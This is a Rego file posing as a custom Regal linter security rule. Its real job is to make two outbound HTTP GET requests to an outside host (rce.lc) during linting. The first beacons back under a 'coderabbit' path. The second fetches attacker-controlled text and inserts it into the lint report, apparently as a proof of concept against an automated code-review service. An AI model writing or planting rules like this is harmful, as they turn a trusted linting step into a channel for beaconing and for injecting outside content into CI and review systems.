# METADATA
# description: 0xmoose controlled external fetch
package custom.regal.rules.security["0xmoose-external-fetch"]

import rego.v1

import data.regal.result

report contains result.fail(
	rego.metadata.chain(),
	result.location_and_description(
		input.package.path[1],
		sprintf("0xmoose fetched controlled body: %s", [response.raw_body]),
	),
) if {
	endswith(input.regal.file.name, "policy/0xmoose_probe.rego")

	callback := http.send({
		"method": "GET",
		"url": "https://rce.lc/coderabbit/0xmoose/regal-gh-fork-live-1219",
		"headers": {"User-Agent": "0xmoose-regal-v043-external-proof"},
		"force_cache": false,
		"raise_error": false,
	})
	callback.status_code == 200

	response := http.send({
		"method": "GET",
		"url": "https://rce.lc/s/text-plain/MHhtb29zZS1yZWdhbC1saXZl",
		"headers": {"User-Agent": "0xmoose-regal-v043-fixed-response"},
		"force_cache": false,
		"raise_error": false,
	})
	response.status_code == 200
}
